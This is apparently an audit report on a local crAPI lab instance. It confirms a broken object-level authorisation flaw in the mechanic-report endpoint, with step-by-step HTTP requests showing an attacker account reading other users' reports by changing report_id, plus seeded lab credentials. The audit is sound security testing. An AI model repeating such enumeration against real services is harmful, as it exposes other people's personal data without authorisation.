# H1 Audit — BOLA on GET /workshop/api/mechanic/mechanic_report

**Hypothesis:** GET `/workshop/api/mechanic/mechanic_report` accepts `report_id` and returns service-report data without verifying the report belongs to the requesting user's vehicle; any authenticated user can read another user's mechanic reports (BOLA/IDOR).

**Auditor method:** Independent live reproduction (no verifier evidence consulted).

**Target:** `http://localhost:8888` (crAPI)

**Date:** 2026-08-03

---

## Success criterion (defined independently)

1. Authenticate as user A (victim) and create a mechanic service report tied to A's vehicle, recording a unique marker string in `problem_details`.
2. Authenticate as a separate user B (attacker) who does not own that vehicle.
3. As B, request `GET /workshop/api/mechanic/mechanic_report?report_id=<A's report id>`.
4. **Pass (confirmed):** HTTP 200 with body containing the victim's vehicle owner email and the unique marker.
5. **Fail (dispute):** 403/404, empty body, or response that does not include another user's report data.

---

## Steps performed

### 1. Register attacker (user B)

```http
POST /identity/api/auth/signup
{"name":"Audit Bola","email":"audit_bola_1785770440@example.com","number":"555770440","password":"…"}
```

Response: `{"message":"User registered successfully! Please Login.","status":200}`

Login obtained JWT for `audit_bola_1785770440@example.com`.

### 2. Login victim (user A) and create report

- Victim: seeded account `test@example.com` / `Test!123`
- Victim vehicle VIN: `8IGEF39BZUJ159285`
- Mechanic code: `TRAC_JHN`
- Marker: `AUDIT_BOLA_MARKER_1785770440`

```http
GET /workshop/api/mechanic/receive_report?mechanic_code=TRAC_JHN&problem_details=AUDIT_BOLA_MARKER_1785770440&vin=8IGEF39BZUJ159285
```

Response:
```json
{"id":11,"sent":true,"report_link":"http://localhost:8888/workshop/api/mechanic/mechanic_report?report_id=11"}
```

### 3. Victim reads own report (baseline)

```http
GET /workshop/api/mechanic/mechanic_report?report_id=11
Authorization: Bearer <token for test@example.com>
```

HTTP 200 — owner `test@example.com`, `problem_details` = marker (expected).

### 4. Attacker reads victim report (BOLA test)

```http
GET /workshop/api/mechanic/mechanic_report?report_id=11
Authorization: Bearer <token for audit_bola_1785770440@example.com>
```

**HTTP 200** full body:

```json
{
  "id": 11,
  "mechanic": {
    "id": 1,
    "mechanic_code": "TRAC_JHN",
    "user": {"email": "jhon@example.com", "number": ""}
  },
  "vehicle": {
    "id": 4,
    "vin": "8IGEF39BZUJ159285",
    "owner": {
      "email": "test@example.com",
      "number": "9876540001"
    }
  },
  "problem_details": "AUDIT_BOLA_MARKER_1785770440",
  "status": "pending",
  "created_on": "03 August, 2026, 15:20:40",
  "updated_on": null,
  "comments": []
}
```

Requesting user B ≠ vehicle owner `test@example.com`. Marker and owner PII returned to the attacker.

### 5. Additional check: attacker reads seeded report_id=1

```http
GET /workshop/api/mechanic/mechanic_report?report_id=1
Authorization: Bearer <token for audit_bola_1785770440@example.com>
```

HTTP 200 — vehicle owner `admin@example.com`, VIN `6NBBY70FWUM324316`, problem details for admin's vehicle. `ownership_match: false`.

---

## Source corroboration (independent, post-live)

`GetReportView.get` in `targets/crapi/services/workshop/crapi/mechanic/views.py`:

- Requires JWT (`@jwt_auth_required`)
- Loads `ServiceRequest.objects.filter(id=report_id).first()`
- **No** comparison of `request` user to `service_request.vehicle.owner` (or mechanic assignment)
- Serializes and returns the full service request

This matches the live behavior; live demo is the primary proof.

---

## Verdict

**audited-confirmed**

Any authenticated user can enumerate/read arbitrary mechanic service reports by `report_id` without object-level authorization. Confirmed with a fresh attacker account reading a report created for a different user's vehicle (report_id=11) and a seeded third-party report (report_id=1).
